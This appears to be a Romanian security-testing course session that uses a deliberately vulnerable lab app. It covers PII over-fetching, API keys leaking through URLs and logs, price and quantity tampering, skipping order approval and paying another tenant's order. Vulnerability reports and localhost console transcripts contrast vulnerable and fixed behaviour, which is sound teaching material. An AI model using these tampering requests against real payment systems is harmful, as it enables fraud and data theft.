| Cache HTTP | răspunsuri cu PII păstrate de browser sau de proxy | header-ul `Cache-Control: no-store` pe rutele autentificate (misiunea sesiunii) |
| Stocarea browserului | token-uri, CNP, profil complet în `localStorage` | DevTools → Application → Storage |
| Log-uri și analytics | corpuri de cereri, URL-uri cu date personale, e-mailuri în evenimente | Capitolul 4; în producție, cu acordul echipei de ops |
| Notificări și e-mailuri | date complete în subiect sau în corpul e-mailului | cutia poștală de test a laboratorului (`/__lab/mailbox`, S3) |
| Mediile de test | copii de producție nemascate pe staging | întrebi de unde vin datele de test; ceri date sintetice sau mascate |

![Foto 3 — Mecanismul unui distrugător de documente, desfăcut](/images/sessions/security-testing-owasp/photos/sec_s7_shredder.jpg)
<span class="image-caption">**Foto 3** — Mecanismul unui distrugător de documente, desfăcut. Cea mai sigură dată personală este cea pe care nu o mai ai: minimizarea și ștergerea la timp reduc impactul oricărui incident viitor, inclusiv al celor pe care încă nu le-ai găsit. Sursa: Raimond Spekking, Wikimedia Commons, licență CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:Paper_shredder_-_detail-9831.jpg).</span>

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-701 – `GET /api/v1/users/:id` întoarce înregistrarea completă (hash MD5 al parolei, CNP, cheie API) pentru orice utilizator, din orice tenant**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A02:2021 / A04:2025 Cryptographic Failures + A01:2021 (BOLA) · API3:2023 BOPLA · CWE-213 Exposure of Sensitive Information Due to Incompatible Policies · CWE-916 · WSTG-INFO-05, WSTG-ATHZ-04 · ASVS 5.0 V14 |
| Severitate | **8.6 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` (calculatorul FIRST) |
| Prioritate propusă | P1 – escaladare la administrator prin cheia API expusă; PII ale tuturor clienților |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Cont folosit | `tenantA_user` (alice@alpha.finpulse.test, rol analyst) |

**Pași de reproducere:**

1. Autentifică-te ca Alice: `POST /api/v1/auth/login` → păstrează tokenul.
2. `GET /api/v1/users/1001` cu `Authorization: Bearer <token>`: răspunsul conține `passwordHash` (32 hex, MD5 fără salt al parolei), `cnp`, `apiKey`, `creditLimit`.
3. `GET /api/v1/users/2001`: răspunsul conține înregistrarea lui Bob din Org Beta, cu CNP și cheie API.
4. `GET /api/v1/users/1002`: răspunsul conține `apiKey` al administratorului. Cu tokenul Alicei, `GET /api/v1/admin/password-audit` răspunde `403`; cu header-ul `X-API-Key: <cheia administratorului>`, aceeași cerere răspunde `200` (acces de administrator, inclusiv la rutele protejate corect pe rol).

**Rezultat așteptat:** pentru propriul tenant, doar `{"id","displayName","role"}`; pentru alt tenant, `404 {"error":"not_found","message":"Resource not found"}`; niciun secret (hash, cheie, token) în niciun răspuns.

**Rezultat obținut:** înregistrarea completă pentru orice id, inclusiv secretele de autentificare (dovezi: transcrierile `s7_02_overfetching` și `s7_01_password_storage`; testele Playwright *GET /users/:id returns only public fields* și *GET /users/:id of another tenant → 404*, eșuate în proiectul `vulnerable`).

**Impact:** confidențialitate ridicată (PII și CNP pentru toți utilizatorii tuturor tenanților) și integritate ridicată (cheia API a administratorului permite orice acțiune administrativă). Hash-urile MD5 fără salt dau parolele simple în câteva secunde, deci compromit și conturile reutilizate pe alte servicii.

**Recomandare de remediere:** DTO de răspuns cu allowlist (`id`, `displayName`, `role`), scoping pe tenant în interogare (alt tenant → 404), cheile API stocate doar ca hash și afișate o singură dată la creare, rotirea tuturor cheilor expuse, migrarea parolelor la Argon2id (re-hash la următorul login, forțarea resetării pentru conturile inactive). Test de regresie: `tests/s7/crypto-logic-ssrf.spec.ts` › *S7 · PII & crypto*.

**Retest:** în `FINPULSE_MODE=secure`, `GET /users/1001` întoarce trei câmpuri, `GET /users/2001` întoarce `404`, auditul arată Argon2id pentru toate conturile → **remediat (verificat)**.
:::

> 💡 Știai că? Vectorul are `VI:H` pentru că cheia API expusă permite **modificări** în numele administratorului. Dacă răspunsul ar conține doar CNP-ul și e-mailul, vectorul corect ar fi `VC:H/VI:N` și scorul ar scădea la **7.1 (High)**. Diferența de 1,5 puncte vine dintr-un singur câmp. De aceea raportul listează exact câmpurile găsite, nu „date sensibile”.

## Capitolul 4: Secrete în URL-uri și în log-uri 📜

::: info 🧠 Perspectivă
O cheie API trimisă corect, în header, rămâne între client și server. Aceeași cheie trimisă în **query string** (`?api_key=…`) ajunge în locuri pe care nici dezvoltatorul, nici testerul nu le văd direct: istoricul browserului, log-urile de acces ale serverului, ale proxy-ului și ale CDN-ului, header-ul `Referer` trimis către alte site-uri, unelte de analytics, capturi de ecran și tichete. Problema ține de A02 (date sensibile transmise nesigur, CWE-598) și de **A09:2021 Security Logging and Monitoring Failures** (A09:2025 Security Logging and Alerting Failures): log-urile trebuie să înregistreze evenimentele de securitate, dar **fără** secretele și datele personale din ele.
:::

### 4.1 Drumul unui URL

![Fig. 6 — Unde ajunge un secret pus în URL](/images/sessions/security-testing-owasp/sec_s7/fig06_url_leak_paths.png)
<span class="image-caption">**Fig. 6** — Unde ajunge un secret pus în URL:</span>

- **Browserul** păstrează URL-ul complet în istoric și în sugestiile barei de adrese; oricine are acces la dispozitiv îl vede.
- **Proxy-ul corporativ, load balancer-ul și CDN-ul** înregistrează de regulă linia de cerere completă, inclusiv query string-ul. Corpul cererii și header-ele de autentificare, de obicei, nu.
- **Serverul aplicației** scrie URL-ul în log-ul de acces, iar log-ul ajunge în ELK, Splunk sau Datadog, unde îl văd zeci de oameni și unde stă luni sau ani.
- **Header-ul `Referer`**: dacă pagina cu secretul în URL încarcă o resursă sau un link extern, browserul poate trimite URL-ul (sau originea, în funcție de `Referrer-Policy`, S2) către terț.
- **Concluzia:** secretele (chei API, token-uri de resetare, token-uri de sesiune, parole) merg **doar** în header-e sau în corpul cererii, iar log-urile maschează parametrii sensibili chiar și când cineva greșește.

### 4.2 Laborator: cheia API în query string și în log-ul de acces

FinPulse acceptă cheia API în header-ul `X-API-Key`. În modul vulnerabil o acceptă și în query string și scrie URL-ul complet în `lab/logs/access.log`; ruta de laborator `GET /__lab/logs/access` afișează ultimele 50 de linii. Cererile de mai jos nu au token (`TOKEN=` gol): autentificarea se face doar prin cheie.

::: info 🧪 Laborator FinPulse: secrete în URL și în log-uri, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ TOKEN= api GET \
  "/api/v1/reports?api_key=fpk_alpha_1001_5c2e9a71d4" "" \
  "{total, error, message} | with_entries(select(.value != null))"
HTTP 200 {"total":3}


qa@finpulse-lab:~$ curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports" -H "X-API-Key: fpk_alpha_1001_5c2e9a71d4"
HTTP 200

qa@finpulse-lab:~$ sleep 0.3; curl -s "http://localhost:3000/__lab/logs/access" | \
  grep -F "/api/v1/reports"
2026-12-08T14:47:27.430Z 127.0.0.1 "GET /api/v1/reports?api_key=fpk_alpha_1001_5c2e9a71d
4" 200 0ms
2026-12-08T14:47:27.442Z 127.0.0.1 "GET /api/v1/reports" 200 1ms
```

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN= api GET \
  "/api/v1/reports?api_key=fpk_alpha_1001_5c2e9a71d4" "" \
  "{total, error, message} | with_entries(select(.value != null))"
HTTP 400 {"error":"bad_request","message":"API keys must be sent in the X-API-Key header
"}


qa@finpulse-lab:~$ curl -s -o /dev/null -w "HTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports" -H "X-API-Key: fpk_alpha_1001_5c2e9a71d4"
HTTP 200

qa@finpulse-lab:~$ sleep 0.3; curl -s "http://localhost:3000/__lab/logs/access" | \
  grep -F "/api/v1/reports"
2026-12-08T14:47:27.789Z 127.0.0.1 "GET /api/v1/reports?api_key=***" 400 1ms
2026-12-08T14:47:27.800Z 127.0.0.1 "GET /api/v1/reports" 200 0ms
```

- **Cheia în query string:** în vulnerabil, cererea trece (`200`, lista rapoartelor Alicei). În securizat, `400` cu mesajul clar `API keys must be sent in the X-API-Key header`: serverul refuză explicit canalul nesigur, în loc să-l ignore.
- **Cheia în header:** `200` în ambele moduri. Remedierea nu a stricat integrarea legitimă.
- **Log-ul de acces:** în vulnerabil, linia conține cheia în clar (`api_key=fpk_alpha_1001_5c2e9a71d4`). În securizat, aceeași linie apare ca `api_key=***` (marcajele de timp și duratele din log diferă la fiecare rulare): funcția `maskSecrets()` din `lab/src/app.js` maschează `api_key`, `token`, `access_token`, `password`, `secret` **înainte** de scriere, chiar dacă cererea este oricum respinsă.
- **De ce contează mascarea și după ce cererea e refuzată:** clientul greșit (un script vechi, un partener) va continua să trimită cheia în URL. Fără mascare, log-ul colectează cheia la fiecare încercare.
:::

### 4.3 Igiena log-urilor: ce trebuie și ce nu trebuie să conțină

| Trebuie să conțină (A09) | Nu are voie să conțină |
|---|---|
| autentificări reușite și eșuate, cu utilizator, IP, moment | parole, chiar și greșite (o parolă greșită este adesea parola corectă cu o greșeală de tastare) |
| refuzuri de autorizare (`403`, `404` cross-tenant), schimbări de rol | token-uri de sesiune, JWT-uri, chei API, token-uri de resetare |
| acțiuni administrative (ștergeri, exporturi, schimbări de configurare) | CNP, numere de card, IBAN complet, date medicale |
| erori de server cu `correlationId` (S2) | corpuri complete de cereri cu PII |
| tranzacții financiare cu id, sumă, stare | secrete de configurare (variabile de mediu complete) |

Pentru tester, auditul log-urilor are două direcții: (1) **există evenimentul?** Faci o acțiune sensibilă (un login eșuat, un `403`, un export) și ceri echipei să-ți arate linia de log corespunzătoare; (2) **e curat?** Cauți în log valorile pe care le-ai trimis: parola de test, cheia, CNP-ul de test. Ambele se pot automatiza: testul Playwright *secrets are masked in the access log* din suita laboratorului face exact a doua verificare.

::: warning 🕵️ Ochiul de Tester: Folosește „canari” în datele de test
Alege valori de test ușor de căutat și unice, de exemplu parola `Canary-7f3a!QA` sau un CNP de test cunoscut, și folosește-le în toate scenariile. La final, caută-le cu `grep` în log-urile de staging, în exporturi, în e-mailurile din cutia de test și în răspunsurile salvate de Playwright (`trace.zip`). Orice apariție în afara câmpului unde le-ai introdus este o scurgere. Tehnica funcționează și pentru „secretul care apare în bundle-ul JavaScript”: cauți valoarea unei chei de test în fișierele `.js` livrate browserului (S2, rutele `/.env` și `/actuator/env`).
:::

::: info 🤖 Co-pilot AI – prompt + guardrails
Un asistent AI este util pentru a construi lista de **câmpuri sensibile** și de **canale de scurgere** dintr-un contract API, fără să-i dai datele reale:

```text
Rol: ești un tester de securitate care face audit de minimizare a datelor (GDPR art. 5, OWASP API3:2023).
Context: mai jos este schema OpenAPI a unui endpoint și lista ecranelor care îl folosesc.
Sarcină:
1. Clasifică fiecare câmp din răspuns: Public / Intern / Confidențial (PII) / Secret.
2. Pentru fiecare ecran, spune ce câmpuri folosește efectiv și ce câmpuri sunt în plus (over-fetching).
3. Propune DTO-ul minimal (allowlist) pentru fiecare ecran.
4. Listează canalele prin care câmpurile Confidențial/Secret ar putea scăpa (log-uri, exporturi, cache, URL, e-mail)
   și testul concret cu care verific fiecare canal.
Nu inventa câmpuri care nu sunt în schemă. Dacă un câmp e ambiguu, marchează-l „de clarificat”.
<SCHEMA OPENAPI FĂRĂ DATE REALE>
<LISTA ECRANELOR>
```

**Guardrails:**

- Lipești **schema**, nu răspunsuri reale: fără CNP-uri, e-mailuri, chei, token-uri sau hash-uri reale, nici măcar „ca exemplu”.
- Clasificarea propusă de AI este o ipoteză. Clasa finală o stabilește politica de date a companiei și DPO-ul, nu modelul.
- AI-ul nu vede ce trimite **efectiv** serverul. Concluzia „câmpul X este over-fetching” se confirmă doar cu un răspuns real din laborator sau din staging.
:::

## Capitolul 5: Business logic: invarianți, prețuri și mașini de stări 🧩

::: info 🧠 Perspectivă
Un scaner automat știe cum arată o injecție SQL, dar nu știe că o comandă FinPulse trebuie aprobată înainte de plată sau că planul Pro costă 199 EUR. Defectele de logică de business (**A04:2021 Insecure Design**, devenit **A06:2025**) apar când aplicația face exact ce i s-a spus, dar i s-a spus prea puțin: nu verifică o regulă pe care toată lumea o considera „evidentă”. Sunt domeniul natural al QA: în cursul de Testare Manuală ai învățat partiționarea în clase de echivalență, valorile limită și tranzițiile de stare. Aici aplici exact aceleași tehnici, cu o întrebare în plus: **ce se întâmplă dacă nu folosesc UI-ul?**
:::

### 5.1 Invarianții: regulile care nu au voie să fie încălcate niciodată

Un **invariant** este o regulă de business adevărată în orice moment, indiferent de calea prin care s-a ajuns acolo. Primul pas al testării logice este să-i scrii explicit, pentru că rareori sunt documentați. Pentru FinPulse:

| # | Invariant | Cum îl încalci în test | Rută |
|---|---|---|---|
| I1 | Prețul unei comenzi vine din catalog, nu de la client | trimiți `unitPrice` și `total` în corp | `POST /orders` |
| I2 | Cantitatea este un întreg între 1 și 100 | `0`, `-3`, `1.5`, `101`, `"2"` | `POST /orders` |
| I3 | O comandă se plătește doar după aprobare | `pay` direct din `draft` sau `submitted` | `POST /orders/:id/pay` |
| I4 | Doar administratorul aprobă | `approve` ca analist | `POST /orders/:id/approve` |
| I5 | Fiecare utilizator își plătește doar comenzile proprii, din tenantul propriu | `pay` pe comanda `5002` (Org Beta) | `POST /orders/:id/pay` |
| I6 | Soldul portofelului nu devine negativ | retrageri mai mari decât soldul, **inclusiv simultane** | `POST /wallet/withdraw` |
| I7 | O sumă retrasă este pozitivă și are cel mult două zecimale | `-500`, `0`, `10.005`, `"80"` | `POST /wallet/withdraw` |
| I8 | Un cupon se aplică o singură dată per utilizator și doar dacă e valid | același cupon de 5 ori în paralel, cuponul expirat | `POST /coupons/redeem` |
| I9 | Aceeași operație reluată (retry) nu se execută de două ori | aceeași retragere cu același `Idempotency-Key` | `POST /wallet/withdraw` |

> 💡 Știai că? WSTG are o secțiune întreagă pentru logica de business (**WSTG-BUSL-01 … 09**): validarea datelor de business (01), falsificarea cererilor (02), verificări de integritate (03), sincronizarea proceselor (04), limitarea numărului de utilizări ale unei funcții (05), ocolirea fluxurilor (06), apărarea împotriva abuzului (07) și upload-urile neașteptate (08, 09, acoperite în S6). Invarianții de mai sus se mapează direct pe 01, 02, 04, 05 și 06.

### 5.2 Prețul și cantitatea: cine are voie să decidă?

![Fig. 7 — Granița de încredere pentru preț: ce calculează clientul și ce calculează serverul](/images/sessions/security-testing-owasp/sec_s7/fig07_price_trust.png)
<span class="image-caption">**Fig. 7** — Granița de încredere pentru preț: ce calculează clientul și ce calculează serverul:</span>

- UI-ul afișează prețul și totalul ca să-l informeze pe utilizator. Este perfect normal să le calculeze și el, pentru o experiență fluidă.
- Problema apare când **serverul acceptă** valorile calculate de client. Tot ce vine din browser trece granița de încredere TB1 din Sesiunea 1 și poate fi modificat: în DevTools, în Postman sau cu un proxy.
- În modul **securizat**, clientul trimite doar `sku` și `quantity`. Serverul ia prețul din catalog, validează cantitatea și calculează totalul; orice `unitPrice` sau `total` trimis este **ignorat**.
- **Concluzia:** testul nu este „pot modifica prețul în formular?”, ci „ce face serverul când primește un preț pe care nu ar fi trebuit să-l primească?”.

::: info 🧪 Laborator FinPulse: preț și cantitate controlate de client, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-PRO","quantity":1}]}' "{id, status, total}"
HTTP 201 {"id":5003,"status":"draft","total":199}


qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-PRO","quantity":1,"unitPrice":0.01}],"total":0.01}' \
  "{id, items, total, error, message} | with_entries(select(.value != null))"
HTTP 201 {"id":5004,"items":[{"sku":"FP-PLAN-PRO","quantity":1,"unitPrice":0.01}],"total
":0.01}


qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-BASIC","quantity":-3}]}' \
  "{id, total, error, message} | with_entries(select(.value != null))"
HTTP 201 {"id":5005,"total":-147}


qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-BASIC","quantity":1.5}]}' \
  "{id, total, error, message} | with_entries(select(.value != null))"
HTTP 201 {"id":5006,"total":73.5}


qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-GOLD","quantity":1}]}' "{error, message}"
HTTP 400 {"error":"bad_request","message":"Unknown sku: FP-PLAN-GOLD"}
```

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-PRO","quantity":1}]}' "{id, status, total}"
HTTP 201 {"id":5003,"status":"draft","total":199}


qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-PRO","quantity":1,"unitPrice":0.01}],"total":0.01}' \
  "{id, items, total, error, message} | with_entries(select(.value != null))"
HTTP 201 {"id":5004,"items":[{"sku":"FP-PLAN-PRO","quantity":1,"unitPrice":199}],"total"
:199}


qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-BASIC","quantity":-3}]}' \
  "{id, total, error, message} | with_entries(select(.value != null))"
HTTP 400 {"error":"bad_request","message":"quantity must be an integer between 1 and 100
"}


qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-BASIC","quantity":1.5}]}' \
  "{id, total, error, message} | with_entries(select(.value != null))"
HTTP 400 {"error":"bad_request","message":"quantity must be an integer between 1 and 100
"}


qa@finpulse-lab:~$ api POST /api/v1/orders \
  '{"items":[{"sku":"FP-PLAN-GOLD","quantity":1}]}' "{error, message}"
HTTP 400 {"error":"bad_request","message":"Unknown sku: FP-PLAN-GOLD"}
```

- **Comanda de referință** (Pro, cantitate 1): `201`, `total: 199` în ambele moduri. Îți trebuie mereu un caz pozitiv, ca să știi că diferențele de mai jos vin din payload, nu dintr-o eroare de mediu.
- **Prețul modificat** (`unitPrice: 0.01`, `total: 0.01`): în vulnerabil, comanda este creată cu prețul trimis de client, **0,01 EUR** pentru un plan de 199 EUR. În securizat, comanda este creată, dar cu prețul din catalog (`199`): câmpurile în plus sunt ignorate în tăcere. Ambele comportamente „securizate” sunt acceptabile (ignorare sau `400`); important este ca prețul final să nu vină de la client.
- **Cantitatea negativă** (`-3`): în vulnerabil, totalul devine **negativ** (`-147`), adică o comandă care „plătește” clientul. În securizat, `400 quantity must be an integer between 1 and 100`.
- **Cantitatea fracționară** (`1.5`): în vulnerabil, `73.5`; în securizat, același `400`. Valorile limită din cursul de Testare Manuală (0, 1, 100, 101, negativ, zecimal, text) sunt aici payload-uri de securitate.
- **SKU inexistent:** `400 Unknown sku: FP-PLAN-GOLD` în ambele moduri. Validarea existenței produsului exista deja; lipsea validarea **valorilor** de business.
:::

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-702 – `POST /api/v1/orders` acceptă prețul unitar și totalul trimise de client; un plan de 199 EUR poate fi comandat cu 0,01 EUR**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A04:2021 / A06:2025 Insecure Design · CWE-602 Client-Side Enforcement of Server-Side Security · CWE-20 · WSTG-BUSL-01, WSTG-BUSL-02 · ASVS 5.0 V2 |
| Severitate | **7.1 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:N/VI:H/VA:N/SC:N/SI:N/SA:N` |
| Prioritate propusă | P1 – pierdere financiară directă, exploatabilă de orice client autentificat |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Cont folosit | `tenantA_user` (alice@alpha.finpulse.test) |

**Pași de reproducere:**

1. Autentifică-te ca Alice.
2. `POST /api/v1/orders` cu `{"items":[{"sku":"FP-PLAN-PRO","quantity":1,"unitPrice":0.01}],"total":0.01}`.
3. Observă răspunsul `201`: `items[0].unitPrice = 0.01`, `total = 0.01`.
4. Variantă: `{"items":[{"sku":"FP-PLAN-BASIC","quantity":-3}]}` → `201` cu `total = -147`.

**Rezultat așteptat:** prețul unitar vine din catalog (`FP-PLAN-PRO` = 199), totalul este calculat de server; cantitățile în afara intervalului 1–100 sau nefiind întregi primesc `400`.

**Rezultat obținut:** serverul folosește valorile clientului (transcrierea `s7_04_price_tampering`; testele *client-supplied unitPrice / total are ignored* și *quantity 0 / -3 / 1.5 is rejected*, eșuate în proiectul `vulnerable`).

**Impact:** orice client cumpără orice plan la prețul ales de el; cantitățile negative generează comenzi cu total negativ (credit în favoarea clientului dacă fluxul de rambursare se bazează pe total). Integritatea datelor financiare este compromisă.

**Recomandare de remediere:** DTO de intrare cu doar `sku` și `quantity`; prețul din catalog; validare de tip și interval pentru cantitate (întreg 1–100); totalul calculat exclusiv pe server și recalculat la fiecare tranziție (submit, pay); alertă la orice comandă cu total ≤ 0.

**Retest:** în `FINPULSE_MODE=secure`, comanda cu `unitPrice: 0.01` are `total: 199`, cantitățile `0`, `-3`, `1.5` primesc `400` → **remediat (verificat)**.
:::

### 5.3 Mașina de stări a comenzii

![Fig. 8 — Mașina de stări a unei comenzi FinPulse: tranzițiile permise și scurtătura vulnerabilă](/images/sessions/security-testing-owasp/sec_s7/fig08_order_state_machine.png)
<span class="image-caption">**Fig. 8** — Mașina de stări a unei comenzi FinPulse: tranzițiile permise și scurtătura vulnerabilă:</span>

- Fluxul corect are patru stări: `draft` → (`submit`, proprietarul) → `submitted` → (`approve`, **doar admin**) → `approved` → (`pay`, proprietarul) → `paid`.
- Fiecare tranziție are **două** condiții: starea curentă corectă și actorul corect. O tranziție nepermisă primește `409 invalid_state`, un actor nepermis primește `403`, iar o comandă din alt tenant `404`.
- În modul **vulnerabil**, `pay` verifică doar că comanda nu este deja `paid`: plata merge direct din `draft` sau din `submitted`, iar aprobarea devine opțională. Este exact scenariul „pasul 4 fără pașii 2 și 3” de pe pagina sesiunii din LMS (onboarding fără KYC).
- **Concluzia:** testezi mașina de stări ca pe un tabel: pentru fiecare stare × fiecare acțiune × fiecare rol, care este răspunsul așteptat? Diagrama de tranziții de stare din cursul de Testare Manuală devine aici un tabel de 4 × 3 × 3 cazuri.

::: info 🧪 Laborator FinPulse: plata fără aprobare, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ ADMIN=$(login admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ ORDER=$(curl -s -X POST "http://localhost:3000/api/v1/orders" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"items":[{"sku":"FP-PLAN-BASIC","quantity":1}]}' | jq -r .id); echo \
  "ORDER=$ORDER"
ORDER=5003

qa@finpulse-lab:~$ api POST /api/v1/orders/$ORDER/submit "" "{id, status}"
HTTP 200 {"id":5003,"status":"submitted"}


qa@finpulse-lab:~$ api POST /api/v1/orders/$ORDER/approve "" "{error, message}"
HTTP 403 {"error":"forbidden","message":"Insufficient permissions"}


qa@finpulse-lab:~$ api POST /api/v1/orders/$ORDER/pay "" \
  "{id, status, charged, error, message} | with_entries(select(.value != null))"
HTTP 200 {"id":5003,"status":"paid","charged":49}


qa@finpulse-lab:~$ TOKEN=$ADMIN api POST /api/v1/orders/$ORDER/approve "" \
  "{id, status, approvedBy, error, message} | with_entries(select(.value != null))"
HTTP 409 {"error":"invalid_state","message":"Cannot approve an order in state paid"}


qa@finpulse-lab:~$ api POST /api/v1/orders/$ORDER/pay "" \
  "{id, status, charged, error, message} | with_entries(select(.value != null))"
HTTP 409 {"error":"invalid_state","message":"Cannot pay an order in state paid"}


qa@finpulse-lab:~$ api POST /api/v1/orders/5002/pay "" \
  "{id, tenantId, status, error, message} | with_entries(select(.value != null))"
HTTP 200 {"id":5002,"tenantId":"t-beta","status":"paid"}
```

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ ADMIN=$(login admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ ORDER=$(curl -s -X POST "http://localhost:3000/api/v1/orders" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d \
  '{"items":[{"sku":"FP-PLAN-BASIC","quantity":1}]}' | jq -r .id); echo \
  "ORDER=$ORDER"
ORDER=5003

qa@finpulse-lab:~$ api POST /api/v1/orders/$ORDER/submit "" "{id, status}"
HTTP 200 {"id":5003,"status":"submitted"}


qa@finpulse-lab:~$ api POST /api/v1/orders/$ORDER/approve "" "{error, message}"
HTTP 403 {"error":"forbidden","message":"Insufficient permissions"}


qa@finpulse-lab:~$ api POST /api/v1/orders/$ORDER/pay "" \
  "{id, status, charged, error, message} | with_entries(select(.value != null))"
HTTP 409 {"error":"invalid_state","message":"Cannot pay an order in state submitted"}


qa@finpulse-lab:~$ TOKEN=$ADMIN api POST /api/v1/orders/$ORDER/approve "" \
  "{id, status, approvedBy, error, message} | with_entries(select(.value != null))"
HTTP 200 {"id":5003,"status":"approved","approvedBy":1002}


qa@finpulse-lab:~$ api POST /api/v1/orders/$ORDER/pay "" \
  "{id, status, charged, error, message} | with_entries(select(.value != null))"
HTTP 200 {"id":5003,"status":"paid","charged":49}


qa@finpulse-lab:~$ api POST /api/v1/orders/5002/pay "" \
  "{id, tenantId, status, error, message} | with_entries(select(.value != null))"
HTTP 404 {"error":"not_found","message":"Resource not found"}
```

- **Aprobarea ca analist:** `403 Insufficient permissions` în ambele moduri. Controlul de rol exista; lipsea controlul de **stare**.
- **Plata fără aprobare:** în vulnerabil, `200` cu `status: paid` și `charged: 49`, deși comanda era doar `submitted`. În securizat, `409 {"error":"invalid_state","message":"Cannot pay an order in state submitted"}`.
- **Calea corectă în securizat:** administratorul aprobă (`approvedBy: 1002`), apoi Alice plătește → `200 paid`. În vulnerabil, aprobarea ulterioară primește `409 Cannot approve an order in state paid`: comanda a „sărit” peste un pas pe care nu-l mai poate parcurge.
- **Comanda altui tenant** (`5002`, Org Beta, `submitted`): în vulnerabil, Alice o **plătește** (BOLA pe o acțiune, nu doar pe o citire). În securizat, `404`. Acesta este unul dintre testele misiunii sesiunii.
:::

### 5.4 Alte defecte de logică pe care le cauți în orice aplicație financiară

- **Rotunjiri și zecimale**: o retragere de `10.005` rotunjită diferit la verificare și la scriere; prețuri cu trei zecimale; conversii valutare repetate (dus-întors) care „produc” bani.
- **Cupoane și reduceri**: aplicarea aceluiași cupon de mai multe ori, combinarea cupoanelor exclusive, cupoane expirate (FinPulse: `BLACKFRIDAY25` → `400 Coupon expired`), reducerea aplicată după calculul taxelor.
- **Rambursări**: rambursare mai mare decât plata, rambursarea unei comenzi neplătite, rambursare urmată de anularea rambursării.
- **Limite**: limita zilnică verificată pe cereri individuale, nu pe suma lor; limita de credit modificabilă prin mass assignment (S4: `creditLimit`).
- **Fluxuri în mai mulți pași**: reluarea unui pas deja făcut (dublă confirmare), sărirea pasului de verificare (KYC, 2FA), revenirea la un pas anterior după ce prețul s-a schimbat.
- **Timpul**: ofertă valabilă „până la miezul nopții” în ce fus orar? Token-uri și cupoane verificate cu ora clientului.

::: warning 🕵️ Ochiul de Tester: Scrie testul de logică înainte să ai bug-ul
Pentru fiecare invariant din tabelul 5.1 scrii un test automat care descrie comportamentul **corect** (statusul și corpul de eroare așteptate), exact cum face suita FinPulse cu `knownVulnerability()`. Testele de logică sunt cele mai valoroase teste de regresie de securitate: nu le găsește niciun scaner, iar un refactoring „nevinovat” (mutarea calculului de preț într-un serviciu nou, de exemplu) le poate reintroduce oricând.
:::

## Capitolul 6: Condiții de cursă și TOCTOU ⏱️

::: info 🧠 Perspectivă
Ai testat până acum cererile **una câte una**. Multe aplicații sunt corecte în acest model și greșite imediat ce două cereri ajung în același timp. O **condiție de cursă** (*race condition*, CWE-362) apare când rezultatul depinde de ordinea în care se intercalează operații concurente. Varianta clasică în aplicațiile web este **TOCTOU** (*Time-Of-Check to Time-Of-Use*, CWE-367): serverul **verifică** o condiție („soldul este suficient”, „cuponul nu a fost folosit”), apoi, după o pauză oricât de scurtă, **acționează** pe baza verificării, care între timp a devenit falsă. Clasificarea OWASP este A04:2021 / A06:2025 (design), pentru că remedierea ține de felul în care este proiectată operația, nu de o validare lipsă.
:::

### 6.1 Fereastra de cursă

![Fig. 9 — Fereastra de cursă TOCTOU: cinci retrageri de 80 EUR dintr-un sold de 100 EUR](/images/sessions/security-testing-owasp/sec_s7/fig09_race_timeline.png)
<span class="image-caption">**Fig. 9** — Fereastra de cursă TOCTOU: cinci retrageri de 80 EUR dintr-un sold de 100 EUR:</span>

- Fiecare cerere face trei pași: **(1) citește** soldul, **(2) verifică** `80 ≤ sold`, **(3) scrie** soldul nou. Între (2) și (3), FinPulse vulnerabil așteaptă 150 ms, simulând apelul către banca parteneră.
- Toate cele cinci cereri ajung în primele milisecunde, deci **toate** citesc soldul `100` și **toate** trec verificarea, înainte ca prima să scrie `20`.
- Scrierile vin apoi una după alta: `20`, `-60`, `-140`, `-220`, `-300`. Cinci retrageri reușite, 400 EUR plătiți dintr-un sold de 100 EUR.
- **Concluzia:** fereastra de cursă nu trebuie să fie de 150 ms ca bug-ul să existe. În sistemele reale este de câteva milisecunde, iar tehnicile moderne de testare (cererile trimise „în același pachet”) o fac exploatabilă și atunci.

![Foto 4 — Două mașini la linia de sosire, la câțiva centimetri una de alta](/images/sessions/security-testing-owasp/photos/sec_s7_photofinish.jpg)
